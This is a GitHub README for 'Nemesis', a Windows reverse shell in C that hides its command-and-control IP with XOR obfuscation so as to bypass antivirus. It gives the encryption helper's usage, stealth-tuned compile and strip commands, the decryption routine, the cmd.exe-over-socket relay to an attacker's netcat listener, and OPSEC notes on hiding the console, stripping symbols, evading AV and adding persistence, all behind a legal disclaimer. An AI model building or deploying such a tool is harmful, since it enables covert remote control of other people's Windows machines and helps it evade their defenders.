# Nemesis : My (Previous) AV bypasser reverse shell script

> ⚠️ **For authorized penetration testing and CTF use only. See [Disclaimer](#disclaimer) below.**

A lightweight Windows reverse shell in C with XOR-obfuscated C2 configuration. The IP address is never stored in plaintext inside the binary — a Python helper generates the encrypted constants, and the shell decrypts them at runtime immediately before connecting, then wipes the buffer.

---


## My message before we go into the repo

Before i start, the file is detected by AV, so i don't really care. But it will still bypass sometimes.

- I don't want to sound like nightmare eclipse or anything (this guy is on another level) but Microsoft defender is doing something really sketchy to the point where it's not even microsoft defender anymore. Microsoft takes exe files that are labeled (unsigned) and manually analyze it to completely making the signiture of the exe file known to AV. This is what anti-virus should do but human interference into personal items (such as folders) is a sensitive concept. 

I don't want to complain on AV doing it's job but 1 day it works, second day by some way detected by AV (same as the Virus total theory which is whenever you upload a file, it's analyzed by specialist in return for your dopamine that will be fried after utilizing your beloved script the next day.)

Let's get into the shell.
## Usage :

```python3 ip-port_enc.py 10.10.10.10 4444```

Result : 

```
static const unsigned char E_IP[] = {
    0x4E,0x4F,0x51,0x4E,0x4F,0x51,0x4E,0x4F,0x51,0x4E,0x4F
};
#define C2_PORT 4444
// DEC(ip, E_IP, 11);
```

<img width="916" height="236" alt="image" src="https://github.com/user-attachments/assets/5543b09a-c096-404d-a797-329683d427e1" />

and change the code on lines 10 through 12 (paste) and change the C2 port to your listening port :

<img width="920" height="190" alt="image" src="https://github.com/user-attachments/assets/b438a59c-2678-4482-8ed3-bc2e425fd6e8" />


For Compilation :

```
x86_64-w64-mingw32-gcc -Os -fno-ident -fno-stack-protector -fno-asynchronous-unwind-tables -fomit-frame-pointer -fno-builtin -mwindows -Wl,--dynamicbase,--nxcompat -Wl,--gc-sections -Wl,-s nemesis.c -lws2_32 -o nemesis.exe

x86_64-w64-mingw32-strip --strip-all -R .comment -R .note nemesis.exe
```

and then transfer the executable to the desired windows 
<img width="957" height="263" alt="image" src="https://github.com/user-attachments/assets/caf5bdea-b62f-42fc-a840-b86f37f9d338" />


## Components

| File                 | Description                                              |
|----------------------|----------------------------------------------------------|
| `ip-port_enc.py`  | Generates XOR-encrypted IP constants and port `#define` |
| `nemesis.c`             | Windows reverse shell, paste generated constants at top  |

---

## How It Works

### XOR Obfuscation

Each character of the IP string is XORed against `0x7F` at build time by the Python script. The C binary stores only the ciphertext byte array. On execution:

```c
static void DEC(char* d, const unsigned char* s, int n) {
    for (int i = 0; i < n; i++) d[i] = s[i] ^ 0x7F;
    d[n] = 0;
}
```

The plaintext IP is reconstructed into a stack buffer, used to build the `sockaddr_in` struct, then immediately zeroed:

```c
memset(ip, 0, sizeof(ip));  // wipe before connect()
```

This means the plaintext IP never persists in memory beyond the `connect()` call, and is absent from static analysis of the binary.

### Shell Architecture

After connecting, the shell spawns `cmd.exe` with stdin/stdout/stderr redirected through anonymous pipes, then enters a relay loop:

```
Attacker (nc)  ◄──TCP──►  Winsock socket  ◄──pipes──►  cmd.exe process
```

- `recv()` → `WriteFile(hInW)` — sends attacker keystrokes to cmd's stdin
- `PeekNamedPipe()` + `ReadFile(hOutR)` → `send()` — forwards cmd output back to attacker
- `GetExitCodeProcess()` — detects cmd exit and tears down cleanly
- `FreeConsole()` — detaches from any visible console window on startup

---

## OPSEC Notes

| Consideration        | Detail                                                              |
|----------------------|---------------------------------------------------------------------|
| Static strings       | IP is XOR-obfuscated; won't appear in `strings` output             |
| Console window       | Suppressed via `FreeConsole()` and `-mwindows` compile flag        |
| Symbol stripping     | Use `-s` (GCC) or `/Od` + no debug info (MSVC)                     |
| AV evasion           | No shellcode, no reflective loading — plain Winsock; YMMV on EDR  |
| Persistence          | Not included — add registry run key or scheduled task as needed    |
| Encryption strength  | Single-byte XOR with fixed key — obfuscation only, not encryption  |

---

## Requirements

- **Compile:** `mingw-w64` (Linux cross-compile) or MSVC/MinGW (Windows)
- **Listener:**  `rlwrap nc` (preferred personally)
- **Target OS:** Windows 11 (So far)
- **Python:** 3.x (standard library only) for `ip-port_enc.py`

---

## Disclaimer

**This tool is provided for educational purposes and authorized security testing only.**

The author(s) accept **no responsibility or liability** for any damage, unauthorized access, data loss, or legal consequences resulting from the use or misuse of this tool. This includes use against any system without explicit written permission from the system owner.

Unauthorized use may violate:
- **Computer Fraud and Abuse Act (CFAA)** — United States
- **Computer Misuse Act 1990** — United Kingdom
- Cybercrime legislation applicable in your jurisdiction

**You are solely responsible for ensuring your use of this tool complies with all applicable laws and regulations.**

> *Use only on systems you own or have been explicitly authorized to test.*
